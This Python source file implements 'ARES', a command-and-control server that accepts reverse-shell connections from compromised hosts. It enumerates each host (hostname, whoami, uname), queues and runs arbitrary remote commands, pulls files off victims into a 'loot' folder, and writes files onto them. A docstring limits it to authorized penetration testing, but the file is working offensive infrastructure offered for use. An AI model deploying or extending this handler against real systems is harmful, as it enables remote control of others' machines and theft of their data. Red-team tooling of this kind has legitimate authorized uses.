"""ARES C2 Handler - Command & Control server for managing reverse shells.
Manages incoming beacon connections, dispatches tasks, collects results.
For authorized penetration testing exercises only.
"""

from __future__ import annotations
import asyncio
import json
import os
import ssl
import time
import uuid
from dataclasses import dataclass, field
from typing import Callable, Optional
from pathlib import Path


@dataclass
class Session:
    """An active C2 session with a compromised host."""
    session_id: str
    remote_ip: str
    remote_port: int
    hostname: str = ""
    username: str = ""
    os_info: str = ""
    arch: str = ""
    pid: int = 0
    connected_at: float = field(default_factory=time.time)
    last_seen: float = field(default_factory=time.time)
    alive: bool = True
    reader: Optional[asyncio.StreamReader] = None
    writer: Optional[asyncio.StreamWriter] = None
    task_queue: list[dict] = field(default_factory=list)
    results: list[dict] = field(default_factory=list)
    loot: list[dict] = field(default_factory=list)
    notes: str = ""

    def to_dict(self) -> dict:
        return {
            "session_id": self.session_id,
            "remote_ip": self.remote_ip,
            "remote_port": self.remote_port,
            "hostname": self.hostname,
            "username": self.username,
            "os_info": self.os_info,
            "arch": self.arch,
            "pid": self.pid,
            "connected_at": self.connected_at,
            "last_seen": self.last_seen,
            "alive": self.alive,
            "pending_tasks": len(self.task_queue),
            "results_count": len(self.results),
            "loot_count": len(self.loot),
            "uptime": round(time.time() - self.connected_at, 1),
        }


class C2Handler:
    """Command & Control server that handles reverse shell connections.

    Supports:
    - TCP reverse shells
    - TLS-encrypted reverse shells
    - Task queuing and result collection
    - Multiple concurrent sessions
    - Session management (interact, background, kill)
    """

    def __init__(self, listen_host: str = "0.0.0.0", listen_port: int = 4443):
        self.listen_host = listen_host
        self.listen_port = listen_port
        self.sessions: dict[str, Session] = {}
        self.server: Optional[asyncio.AbstractServer] = None
        self.running = False
        self.on_session: Optional[Callable] = None  # callback for new sessions
        self.on_result: Optional[Callable] = None   # callback for task results
        self.log_dir = Path("data/c2_logs")
        self.log_dir.mkdir(parents=True, exist_ok=True)
        self._event_log: list[dict] = []

    def _log_event(self, event_type: str, session_id: str, data: dict = None):
        entry = {
            "timestamp": time.time(),
            "type": event_type,
            "session_id": session_id,
            "data": data or {},
        }
        self._event_log.append(entry)
        # Persist to log file
        log_path = self.log_dir / f"c2_events_{time.strftime('%Y%m%d')}.jsonl"
        with open(log_path, "a") as f:
            f.write(json.dumps(entry) + "\n")

    async def start(self, use_tls: bool = False):
        """Start the C2 listener."""
        ssl_ctx = None
        if use_tls:
            ssl_ctx = self._create_ssl_context()

        self.server = await asyncio.start_server(
            self._handle_connection,
            self.listen_host,
            self.listen_port,
            ssl=ssl_ctx,
        )
        self.running = True
        self._log_event("listener_start", "", {"host": self.listen_host, "port": self.listen_port, "tls": use_tls})
        print(f"[C2] Listening on {self.listen_host}:{self.listen_port} {'(TLS)' if use_tls else '(TCP)'}")

        async with self.server:
            await self.server.serve_forever()

    def _create_ssl_context(self) -> ssl.SSLContext:
        """Create a self-signed SSL context for encrypted C2."""
        cert_dir = self.log_dir / "certs"
        cert_dir.mkdir(exist_ok=True)
        cert_file = cert_dir / "c2_cert.pem"
        key_file = cert_dir / "c2_key.pem"

        if not cert_file.exists():
            # Generate self-signed cert using openssl
            os.system(
                f"openssl req -x509 -newkey rsa:2048 -keyout {key_file} -out {cert_file} "
                f"-days 365 -nodes -subj '/CN=ares-c2' 2>/dev/null"
            )

        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        ctx.load_cert_chain(str(cert_file), str(key_file))
        return ctx

    async def _handle_connection(self, reader: asyncio.StreamReader, writer: asyncio.StreamWriter):
        """Handle a new incoming reverse shell connection."""
        peer = writer.get_extra_info("peername")
        session_id = str(uuid.uuid4())[:8]

        session = Session(
            session_id=session_id,
            remote_ip=peer[0] if peer else "unknown",
            remote_port=peer[1] if peer else 0,
            reader=reader,
            writer=writer,
        )
        self.sessions[session_id] = session
        self._log_event("session_open", session_id, {"remote": f"{peer[0]}:{peer[1]}" if peer else "unknown"})
        print(f"[C2] New session {session_id} from {peer[0]}:{peer[1]}" if peer else f"[C2] New session {session_id}")

        # Gather initial system info
        await self._enumerate_session(session)

        if self.on_session:
            self.on_session(session)

        # Session loop - process task queue and maintain keepalive
        try:
            while session.alive:
                # Process any queued tasks
                if session.task_queue:
                    task = session.task_queue.pop(0)
                    result = await self._execute_task(session, task)
                    session.results.append(result)
                    if self.on_result:
                        self.on_result(session, result)
                else:
                    # Keepalive check
                    await asyncio.sleep(1)
                    session.last_seen = time.time()

        except (ConnectionError, asyncio.IncompleteReadError, BrokenPipeError):
            pass
        finally:
            session.alive = False
            self._log_event("session_close", session_id)
            print(f"[C2] Session {session_id} closed")
            try:
                writer.close()
                await writer.wait_closed()
            except Exception:
                pass

    async def _send_command(self, session: Session, command: str, timeout: float = 30) -> str:
        """Send a command to a session and receive output."""
        if not session.alive or not session.writer:
            return "[ERROR] Session not alive"

        try:
            # Send command with newline delimiter
            payload = (command + "\n").encode("utf-8")
            session.writer.write(payload)
            await session.writer.drain()

            # Read response with timeout
            # We read until we see our end-of-output marker
            marker = "__ARES_EOC__"
            full_cmd = f"{command}; echo {marker}\n"
            session.writer.write(full_cmd.encode("utf-8"))
            await session.writer.drain()

            output = b""
            try:
                while True:
                    chunk = await asyncio.wait_for(session.reader.read(8192), timeout=timeout)
                    if not chunk:
                        break
                    output += chunk
                    if marker.encode() in output:
                        break
            except asyncio.TimeoutError:
                pass

            result = output.decode("utf-8", errors="replace")
            # Clean up marker
            result = result.replace(marker, "").strip()
            # Remove the echoed command
            lines = result.split("\n")
            cleaned = [l for l in lines if command not in l and marker not in l]
            return "\n".join(cleaned).strip()

        except (ConnectionError, BrokenPipeError, OSError) as e:
            session.alive = False
            return f"[ERROR] Connection lost: {e}"

    async def _enumerate_session(self, session: Session):
        """Gather initial intelligence from a new session."""
        # Get hostname
        hostname = await self._send_command(session, "hostname", timeout=5)
        session.hostname = hostname.strip() if hostname else "unknown"

        # Get username
        username = await self._send_command(session, "whoami", timeout=5)
        session.username = username.strip() if username else "unknown"

        # Get OS info
        os_info = await self._send_command(session, "uname -a 2>/dev/null || ver", timeout=5)
        session.os_info = os_info.strip()[:200] if os_info else "unknown"

        # Get architecture
        arch = await self._send_command(session, "uname -m 2>/dev/null || echo unknown", timeout=5)
        session.arch = arch.strip() if arch else "unknown"

        # Get PID of shell
        pid = await self._send_command(session, "echo $$", timeout=5)
        try:
            session.pid = int(pid.strip())
        except (ValueError, AttributeError):
            pass

        self._log_event("session_enum", session.session_id, {
            "hostname": session.hostname,
            "username": session.username,
            "os": session.os_info[:100],
            "arch": session.arch,
        })

    async def _execute_task(self, session: Session, task: dict) -> dict:
        """Execute a queued task on a session."""
        task_type = task.get("type", "command")
        result = {
            "task_id": task.get("id", str(uuid.uuid4())[:8]),
            "type": task_type,
            "timestamp": time.time(),
            "session_id": session.session_id,
            "success": False,
            "output": "",
        }

        if task_type == "command":
            output = await self._send_command(session, task["command"], timeout=task.get("timeout", 30))
            result["output"] = output
            result["command"] = task["command"]
            result["success"] = "[ERROR]" not in output

        elif task_type == "download":
            # Read a remote file
            remote_path = task["path"]
            output = await self._send_command(session, f"cat {remote_path} 2>&1", timeout=15)
            result["output"] = output
            result["path"] = remote_path
            result["success"] = "No such file" not in output and "Permission denied" not in output
            if result["success"]:
                # Save to loot
                loot_path = self.log_dir / "loot" / session.session_id
                loot_path.mkdir(parents=True, exist_ok=True)
                safe_name = remote_path.replace("/", "_").replace("\\", "_")
                with open(loot_path / safe_name, "w") as f:
                    f.write(output)
                session.loot.append({"type": "file", "path": remote_path, "local": str(loot_path / safe_name)})

        elif task_type == "upload":
            # Write content to remote file
            remote_path = task["path"]
            content = task["content"]
            # Use echo/printf to write
            escaped = content.replace("'", "'\\''")
            output = await self._send_command(session, f"printf '%s' '{escaped}' > {remote_path} && echo OK", timeout=10)
            result["success"] = "OK" in output
            result["output"] = output

        self._log_event("task_complete", session.session_id, {
            "task_type": task_type,
            "success": result["success"],
        })
        return result

    # === Session Management API ===

    def queue_task(self, session_id: str, task: dict) -> bool:
        """Queue a task for a session."""
        session = self.sessions.get(session_id)
        if not session or not session.alive:
            return False
        task["id"] = task.get("id", str(uuid.uuid4())[:8])
        session.task_queue.append(task)
        return True

    def run_command(self, session_id: str, command: str, timeout: float = 30) -> bool:
        """Queue a command for execution."""
        return self.queue_task(session_id, {
            "type": "command",
            "command": command,
            "timeout": timeout,
        })

    def download_file(self, session_id: str, remote_path: str) -> bool:
        """Queue a file download."""
        return self.queue_task(session_id, {
            "type": "download",
            "path": remote_path,
        })

    def kill_session(self, session_id: str) -> bool:
        """Kill a session."""
        session = self.sessions.get(session_id)
        if session:
            session.alive = False
            if session.writer:
                try:
                    session.writer.close()
                except Exception:
                    pass
            return True
        return False

    def get_sessions(self) -> list[dict]:
        """Get all sessions."""
        return [s.to_dict() for s in self.sessions.values()]

    def get_active_sessions(self) -> list[Session]:
        """Get active sessions."""
        return [s for s in self.sessions.values() if s.alive]

    def get_session(self, session_id: str) -> Optional[Session]:
        return self.sessions.get(session_id)

    def get_results(self, session_id: str) -> list[dict]:
        session = self.sessions.get(session_id)
        return session.results if session else []

    def get_loot(self, session_id: str = "") -> list[dict]:
        if session_id:
            session = self.sessions.get(session_id)
            return session.loot if session else []
        return [item for s in self.sessions.values() for item in s.loot]

    def get_event_log(self, limit: int = 100) -> list[dict]:
        return self._event_log[-limit:]

    def get_status(self) -> dict:
        active = [s for s in self.sessions.values() if s.alive]
        return {
            "listening": self.running,
            "listen_address": f"{self.listen_host}:{self.listen_port}",
            "total_sessions": len(self.sessions),
            "active_sessions": len(active),
            "total_results": sum(len(s.results) for s in self.sessions.values()),
            "total_loot": sum(len(s.loot) for s in self.sessions.values()),
            "sessions": [s.to_dict() for s in self.sessions.values()],
        }

    async def stop(self):
        """Stop the C2 handler."""
        self.running = False
        # Kill all sessions
        for session in self.sessions.values():
            session.alive = False
            if session.writer:
                try:
                    session.writer.close()
                except Exception:
                    pass
        if self.server:
            self.server.close()
            await self.server.wait_closed()
